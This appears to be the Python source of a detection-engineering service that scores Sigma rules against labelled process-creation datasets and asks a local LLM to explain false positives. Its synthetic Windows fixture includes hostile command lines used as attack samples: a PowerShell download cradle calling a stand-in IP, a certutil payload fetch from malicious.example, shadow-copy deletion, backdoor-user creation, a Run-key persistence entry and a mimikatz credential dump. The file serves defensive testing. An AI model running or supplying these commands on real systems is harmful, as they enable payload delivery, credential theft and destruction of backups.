"""Agent B: statistical validation of Sigma rules on labelled datasets.

Rules are evaluated through app.services.detection.sigma_runtime, the same normalization, matcher
and safe-process policy the Detection Engine uses at runtime, so validated metrics describe exactly
what will run. Ground truth comes from labelled datasets (manager/knowledge/validation), never from a
LARP detector flag such as process_info.is_suspicious.
"""
import hashlib
import json
import logging
import re
from functools import lru_cache
from pathlib import Path
from typing import Dict, Any, Optional, List, Tuple

import httpx

from app.services.ai.ai_client import MODEL_KEEP_ALIVE, ollama_options
import pandas as pd
import yaml

from app.services.ai.ai_client import DEFAULT_MODEL, OLLAMA_URL
from app.services.ai.harvest_context import expected_product, web_shell_context
from app.services.detection import sigma_runtime

logger = logging.getLogger("larp.ai.validation")

VALIDATION_EXPLANATION_MODEL = DEFAULT_MODEL
DATASET_DIR = Path(__file__).resolve().parents[3] / "knowledge" / "validation"
LINUX_DATASET = "linux_process_v1.jsonl"
MIN_ATTACK = 5
MIN_BENIGN = 10

# Legacy Windows fixture, kept for Windows rules and labelled for what it is: synthetic.
WINDOWS_FIXTURE = [
    ("explorer.exe", "C:\\Windows\\Explorer.EXE", "userinit.exe", None),
    ("svchost.exe", "C:\\Windows\\system32\\svchost.exe -k netsvcs -p", "services.exe", None),
    ("chrome.exe", "\"C:\\Program Files\\Google\\Chrome\\chrome.exe\" --type=renderer", "chrome.exe", None),
    ("python.exe", "python.exe C:\\larp\\agent\\win_agent_minimal.py", "cmd.exe", None),
    ("powershell.exe", "powershell.exe -ExecutionPolicy Bypass -File C:\\Scripts\\backup.ps1", "taskeng.exe", None),
    ("cmd.exe", "cmd.exe /c echo %PATH%", "explorer.exe", None),
    ("conhost.exe", "\\??\\C:\\Windows\\system32\\conhost.exe 0xffffffff -ForceV1", "cmd.exe", None),
    ("code.exe", "\"C:\\Users\\dev\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe\"", "explorer.exe", None),
    ("nginx.exe", "nginx -g \"daemon off;\"", "systemd", None),
    ("bash", "/bin/bash /usr/local/bin/healthcheck.sh", "cron", None),
    ("powershell.exe", "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA", "winword.exe", "t1059.001"),
    ("powershell.exe", "powershell.exe -nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://192.0.2.4/rev.ps1')", "excel.exe", "t1059.001"),
    ("vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", "cmd.exe", "t1490"),
    ("wmic.exe", "wmic shadowcopy delete /nointeractive", "cmd.exe", "t1490"),
    ("certutil.exe", "certutil.exe -urlcache -split -f http://malicious.example/payload.exe payload.exe", "cmd.exe", "t1105"),
    ("net.exe", "net user backdoor P@ssw0rd123! /add", "powershell.exe", "t1136.001"),
    ("reg.exe", "reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Backdoor /t REG_SZ /d C:\\bad.exe", "cmd.exe", "t1547.001"),
    ("mimikatz.exe", "mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" exit", "cmd.exe", "t1003.001"),
    ("rundll32.exe", "rundll32.exe C:\\temp\\malicious.dll,EntryPoint", "cmd.exe", "t1218.011"),
    ("whoami.exe", "whoami /priv", "cmd.exe", "t1033"),
]


# Labelled scenarios in which a process (web app, network daemon) spawns a shell.
SHELL_SPAWN_SCENARIO = re.compile(r"^(command_injection_|service_shell_|authorized_attack_emulation$)")


def _record(event_id, source, scenario, label, process, parent):
    raw = {**process, "parent_name": (parent or {}).get("name"), "parent_exe": (parent or {}).get("exe"),
           "parent_cmdline": (parent or {}).get("cmdline")}
    return {"event_id": event_id, "source": source, "scenario": scenario, "label": int(label),
            "event": sigma_runtime.normalize_event(raw)}


@lru_cache(maxsize=4)
def _load_jsonl(name: str) -> Tuple[Tuple[dict, ...], str]:
    path = DATASET_DIR / name
    text = path.read_text(encoding="utf-8")
    records = []
    for line in text.splitlines():
        row = json.loads(line)
        if row["ground_truth_label"] not in ("attack", "benign"):
            raise ValueError("Unknown ground truth label")
        records.append(_record(row["event_id"], row["source"], row["scenario"],
                               row["ground_truth_label"] == "attack", row["process"], row.get("parent")))
    return tuple(records), hashlib.sha256(text.encode()).hexdigest()[:16]


def labelled_dataset(rule: dict) -> Tuple[List[dict], Dict[str, Any]]:
    """Labelled records for the rule's platform plus a description of where they came from."""
    source = rule.get("logsource") or {}
    product = source.get("product")
    tags = {str(t).lower() for t in rule.get("tags", [])}
    meta = {"datasets": [], "product": product, "category": source.get("category")}
    if source.get("category") != "process_creation":
        return [], {**meta, "reason": "No labelled dataset for this event category"}
    if product == "linux":
        linux, digest = _load_jsonl(LINUX_DATASET)
        selection = rule["detection"]["selection"]
        parent_values = [str(value) for key, value in selection.items()
                         if sigma_runtime.FIELD_ALIASES.get(key.lower().split("|")[0]) in
                         {"parent_name", "parent_exe", "parent_cmdline"}]
        web_parent = any(re.search(r"nginx|apache|httpd|flask|gunicorn|uwsgi|php-fpm|web|app\.py", v, re.I)
                         for v in parent_values)
        web_shell = ("attack.t1059.004" in tags and web_parent) or web_shell_context(str(rule.get("title", "")))
        parent_keys = [key for key in selection if sigma_runtime.FIELD_ALIASES.get(key.lower().split("|")[0])
                       in {"parent_name", "parent_exe", "parent_cmdline"}]
        meta["datasets"] = [{"name": LINUX_DATASET, "sha256": digest}]
        if parent_keys and (web_shell or "attack.t1059.004" in tags):
            # "<parent> spawns a shell": the relevant attacks are the shell-spawn samples whose parent is the one
            # the rule names. Recall measured on another parent (a Flask app for an ircd rule) would only say
            # the dataset lacks that kind of attack, not that the rule is wrong.
            family = [r for r in linux if r["label"] and SHELL_SPAWN_SCENARIO.match(r["scenario"])]
            criteria = {key: selection[key] for key in parent_keys}
            same_kind = [r for r in family if sigma_runtime.match_selection(criteria, r["event"])]
            meta["coverage"] = {"parent_criteria": criteria, "shell_spawn_attacks": len(family),
                                "same_parent_attacks": len(same_kind)}
            records = [r for r in linux if not r["label"]] + same_kind
            if not same_kind:
                meta["coverage_reason"] = (
                    f"Bộ dữ liệu có {len(family)} mẫu tấn công 'tiến trình sinh shell' nhưng không mẫu nào có tiến "
                    f"trình cha khớp {criteria}: không đo được Recall cho loại tấn công này. Đây là thiếu mẫu cùng "
                    "loại trong bộ dữ liệu, không chứng minh rule sai; xem dry-run 24 giờ trên telemetry thật.")
        else:
            records = [r for r in linux if not r["label"] or (web_shell and SHELL_SPAWN_SCENARIO.match(r["scenario"]))]
    elif product == "windows":
        records = []
        for n, (name, cmd, parent, technique) in enumerate(WINDOWS_FIXTURE, start=1):
            if technique and f"attack.{technique}" not in tags:
                continue
            scenario = technique or "baseline"
            label = technique is not None
            records.append(_record(f"win-fixture-{n:02d}", "synthetic_windows_fixture", scenario, label,
                                   {"name": name, "exe": name, "cmdline": cmd}, {"name": parent, "exe": parent}))
        meta["datasets"] = [{"name": "windows_fixture_v1", "sha256": None}]
    else:
        return [], {**meta, "reason": "No labelled dataset for this platform"}
    if not any(r["label"] for r in records):
        # Recall cannot be measured, but the false-positive rate only needs benign samples.
        meta["reason"] = "No labelled attack scenario corresponds to the rule target"
        meta["benign_only"] = True
    return records, meta


def records_from_dataframe(df: pd.DataFrame, ground_truth: pd.Series) -> List[dict]:
    """Caller-supplied evaluation data (legacy DataFrame shape: process/cmdline/parent columns)."""
    rows = []
    for position, (_, row) in enumerate(df.iterrows()):
        data = {k: v for k, v in row.to_dict().items() if v is not None and v == v}
        process = {"name": data.get("process") or data.get("name"), "exe": data.get("exe"),
                   "cmdline": data.get("cmdline"), "pid": data.get("pid"), "ppid": data.get("ppid")}
        parent = {"name": data.get("parent"), "exe": data.get("parent_exe"), "cmdline": data.get("parent_cmdline")}
        rows.append(_record(str(data.get("event_id", position)), "caller_supplied", data.get("scenario", ""),
                            int(ground_truth.iloc[position]), process, parent))
    return rows


def summarize(records: List[dict], meta: Dict[str, Any]) -> Dict[str, Any]:
    by_source: Dict[str, Dict[str, int]] = {}
    for r in records:
        slot = by_source.setdefault(r["source"], {"attack": 0, "benign": 0})
        slot["attack" if r["label"] else "benign"] += 1
    attack = sum(r["label"] for r in records)
    return {**meta, "total": len(records), "attack": attack, "benign": len(records) - attack,
            "by_source": by_source, "label_source": "nhãn ground truth độc lập (không dùng is_suspicious)"}


def _sample(record: dict) -> Dict[str, Any]:
    e = record["event"]
    return {"event_id": record["event_id"], "scenario": record["scenario"], "source": record["source"],
            "process": e.get("name"), "exe": e.get("exe"), "cmdline": e.get("cmdline"),
            "parent": e.get("parent_name"), "parent_cmdline": e.get("parent_cmdline")}


NARRATIVE_VALUE = re.compile(r"\b(adversar(?:y|ies)|attackers?|exploit\w*|malicious|suspicious|threat actors?|hackers?)\b", re.I)
LINUX_VALUE = re.compile(r"^/(?:usr/)?s?bin/|^/(?:usr/)?(?:ba|da|z|k)?sh$|^/sh$", re.I)
WINDOWS_VALUE = re.compile(r"\.exe\b|^[a-z]:\\|\\windows\\", re.I)
SAMPLE_NOTE = ("Bộ dữ liệu nhỏ và mẫu tấn công là synthetic: kết quả cho biết rule chạy đúng trên các kịch bản đã biết, "
               "không chứng minh rule sẵn sàng cho production.")


def quality_problems(rule: dict) -> List[str]:
    """Rule defects that need no dataset: a platform the values cannot occur on, or narrative-only values."""
    product = str((rule.get("logsource") or {}).get("product") or "").lower()
    problems = []
    values = []
    for field, value in rule["detection"]["selection"].items():
        for item in value if isinstance(value, list) else [value]:
            values.append((str(field), str(item)))
    foreign = WINDOWS_VALUE if product == "linux" else LINUX_VALUE if product == "windows" else None
    mismatched = [v for f, v in values if foreign and f.lower().split("|")[0] in
                  ("image", "parentimage", "exe", "parent_exe") and foreign.search(v)]
    if mismatched:
        problems.append(f"logsource.product '{product}' nhưng giá trị thuộc nền tảng khác: {', '.join(mismatched[:3])}")
    narrative = [v for _, v in values if NARRATIVE_VALUE.search(v)]
    if narrative and len(narrative) == len(values):
        problems.append(f"Chỉ khớp từ ngữ mô tả CTI ({', '.join(narrative[:3])}), không phải dấu hiệu quan sát được")
    return problems


def _failure(verdict, reason, **extra):
    return {"passed": False, "verdict": verdict, "reason": reason, "fpr": None, "precision": None,
            "recall": None, "f1": None, "confusion": None, "fp_samples": [], "fn_samples": [], **extra}


class ValidationService:
    """Agent B: deterministic statistics on labelled data; the LLM only explains false positives."""

    def __init__(self, ollama_url: str = OLLAMA_URL, model: str = VALIDATION_EXPLANATION_MODEL):
        self.ollama_url = ollama_url
        self.model = model

    async def validate_rule(
        self,
        rule_yaml: str,
        historical_logs_df: Optional[pd.DataFrame] = None,
        ground_truth: Optional[pd.Series] = None,
        fpr_threshold: float = 0.05,
        precision_threshold: float = 0.95,
        db_session=None,  # kept for compatibility; validation no longer reads detector-labelled DB rows
        cti_text: str = "",
    ) -> Dict[str, Any]:
        try:
            rule = yaml.safe_load(rule_yaml)
        except yaml.YAMLError as e:
            return _failure("FAILED", f"YAML syntax error: {e.__class__.__name__}")
        if not isinstance(rule, dict) or not isinstance(rule.get("detection"), dict):
            return _failure("FAILED", "Missing or invalid 'detection' block in Sigma rule")
        if not isinstance(rule.get("logsource", {}), dict):
            return _failure("FAILED", "Invalid logsource mapping")
        supported, support_reason = sigma_runtime.check_support(rule)
        if not supported:
            return _failure("UNSUPPORTED_BY_ENGINE", support_reason, engine_supported=False)

        problems = quality_problems(rule)
        if problems:
            return _failure("FAILED", "Rule không hợp lệ: " + "; ".join(problems), quality_problems=problems)

        if historical_logs_df is not None and ground_truth is not None:
            records = records_from_dataframe(historical_logs_df, ground_truth)
            meta = {"datasets": [{"name": "caller_supplied", "sha256": None}], "product": "caller"}
        else:
            try:
                expected = expected_product(cti_text)
                if expected and (rule.get("logsource") or {}).get("product") != expected:
                    return _failure("INCONCLUSIVE", f"CTI requires {expected}; regenerate the rule for that platform")
                records, meta = labelled_dataset(rule)
            except (OSError, ValueError, KeyError) as exc:
                return _failure("INCONCLUSIVE", f"Dataset unavailable: {exc}")
        dataset = summarize(records, meta)
        if meta.get("coverage"):
            dataset["coverage"] = meta["coverage"]
        if meta.get("reason") and not (meta.get("benign_only") and dataset["benign"] >= MIN_BENIGN):
            return _failure("INCONCLUSIVE", meta["reason"], dataset=dataset)
        if not meta.get("benign_only") and (dataset["attack"] < MIN_ATTACK or dataset["benign"] < MIN_BENIGN):
            if historical_logs_df is None or not dataset["attack"] or not dataset["benign"]:
                return _failure("INCONCLUSIVE", f"Chưa đủ dữ liệu: cần ít nhất {MIN_ATTACK} mẫu tấn công và "
                                f"{MIN_BENIGN} mẫu benign có nhãn cho nền tảng này.", dataset=dataset)

        mitre = [str(t).split(".", 1)[-1].upper() for t in rule.get("tags") or [] if str(t).lower().startswith("attack.t")]
        matched = {id(e) for e in sigma_runtime.matching_events(
            rule, [r["event"] for r in records], mitre=mitre, name=str(rule.get("title") or ""))}
        tp = fp = fn = tn = 0
        fp_samples, fn_samples = [], []
        for r in records:
            hit = id(r["event"]) in matched
            if hit and r["label"]:
                tp += 1
            elif hit:
                fp += 1
                fp_samples.append(_sample(r))
            elif r["label"]:
                fn += 1
                fn_samples.append(_sample(r))
            else:
                tn += 1
        benign, attack = fp + tn, tp + fn
        fpr = fp / benign if benign else 0.0
        precision = tp / (tp + fp) if (tp + fp) else None
        recall = tp / attack if attack else None
        f1 = 2 * tp / (2 * tp + fp + fn) if 2 * tp + fp + fn else None

        if meta.get("benign_only"):
            # Benign samples only: a measured false-positive rate can fail the rule; it can never pass it.
            if fpr > fpr_threshold:
                verdict, reason = "FAILED", (f"Không đạt: khớp {fp}/{benign} mẫu benign (FPR {fpr:.2%} vượt ngưỡng "
                                             f"{fpr_threshold:.2%}). Không có mẫu tấn công tương ứng để đo Recall.")
            else:
                verdict, reason = "INCONCLUSIVE", (
                    (meta["coverage_reason"] + f" FPR đo trên {benign} mẫu benign là {fpr:.2%}.")
                    if meta.get("coverage_reason") else
                    (f"Chưa có mẫu tấn công có nhãn cho mục tiêu này nên không đo được "
                     f"Recall/Precision; FPR đo trên {benign} mẫu benign là {fpr:.2%}."))
                if fp == 0:
                    reason += (" Rule không khớp mẫu nào: kiểm tra điều kiện có xảy ra được trên telemetry thật "
                               "(xem dry-run 24 giờ) trước khi kích hoạt.")
            precision = recall = f1 = None
            passed = False
        else:
            # Relevant labelled attacks are present here, so matching nothing is a measured miss (recall 0).
            passed = tp > 0 and fpr <= fpr_threshold and (precision or 0) >= precision_threshold
            verdict = "PASSED" if passed else "FAILED"
            if passed:
                reason = (f"Đạt: FPR {fpr:.2%}, Precision {precision:.2%}, Recall {recall:.2%} trên "
                          f"{len(records)} mẫu có nhãn.")
            else:
                reasons = []
                if tp == 0:
                    reasons.append(f"không phát hiện mẫu nào trong {attack} mẫu tấn công liên quan (Recall 0%)")
                if fpr > fpr_threshold:
                    reasons.append(f"FPR {fpr:.2%} vượt ngưỡng {fpr_threshold:.2%}")
                if precision is not None and precision < precision_threshold:
                    reasons.append(f"Precision {precision:.2%} dưới ngưỡng {precision_threshold:.2%}")
                reason = "Không đạt: " + "; ".join(reasons)
        synthetic = all(r["source"].startswith("synthetic") for r in records if r["label"])
        if synthetic and any(r["label"] for r in records):
            dataset["limitations"] = SAMPLE_NOTE

        result: Dict[str, Any] = {
            "passed": passed, "verdict": verdict, "reason": reason, "engine_supported": True,
            "fpr": round(fpr, 4) if benign else None,
            "precision": None if precision is None or verdict == "INCONCLUSIVE" else round(precision, 4),
            "recall": None if recall is None or verdict == "INCONCLUSIVE" else round(recall, 4),
            "f1": None if f1 is None or verdict == "INCONCLUSIVE" else round(f1, 4),
            "confusion": {"tp": tp, "fp": fp, "fn": fn, "tn": tn},
            "fp_samples": fp_samples[:20], "fn_samples": fn_samples[:20],
            "thresholds": {"fpr": fpr_threshold, "precision": precision_threshold},
            "dataset": dataset,
        }
        if fpr > fpr_threshold and fp_samples:
            try:
                explanation = await self._generate_llm_fp_explanation(rule_yaml, fp_samples[:5], fpr)
                if explanation:
                    result["llm_explanation"] = explanation
            except Exception as e:
                logger.warning(f"Failed to generate LLM explanation for high FPR: {e}")
        return result

    async def _generate_llm_fp_explanation(
        self, rule_yaml: str, fp_samples: List[Dict[str, Any]], fpr: float
    ) -> Optional[str]:
        """
        Optional Agent B -> Agent A: Call LLM to explain why rule fires FP and suggest exclusions.
        """
        prompt = (
            f"You are a Senior SOC Detection Engineer. The following Sigma rule was tested on historical logs "
            f"and produced an unacceptably high False Positive Rate (FPR: {fpr:.2%}).\n\n"
            f"Sigma Rule:\n```yaml\n{rule_yaml}\n```\n\n"
            f"False Positive Samples from benign environment:\n{fp_samples}\n\n"
            f"Provide a concise analysis (max 3 sentences) explaining why this rule generated false positives, "
            f"and provide a concrete YAML filter block to exclude benign activity."
        )

        payload = {
            "model": self.model,
            "messages": [
                {"role": "system", "content": "You are an expert EDR detection engineer. Be concise and precise."},
                {"role": "user", "content": prompt}
            ],
            "stream": False,
            "keep_alive": MODEL_KEEP_ALIVE,
            "options": ollama_options(temperature=0.2, num_predict=400),
        }

        async with httpx.AsyncClient(timeout=15.0) as client:
            resp = await client.post(f"{self.ollama_url}/api/chat", json=payload)
            if resp.status_code == 200:
                data = resp.json()
                content = data.get("message", {}).get("content", "")
                # Strip think tags if present
                clean = re.sub(r"<think>.*?</think>", "", content, flags=re.DOTALL).strip()
                return clean or content.strip()
        return None


validation_service = ValidationService()
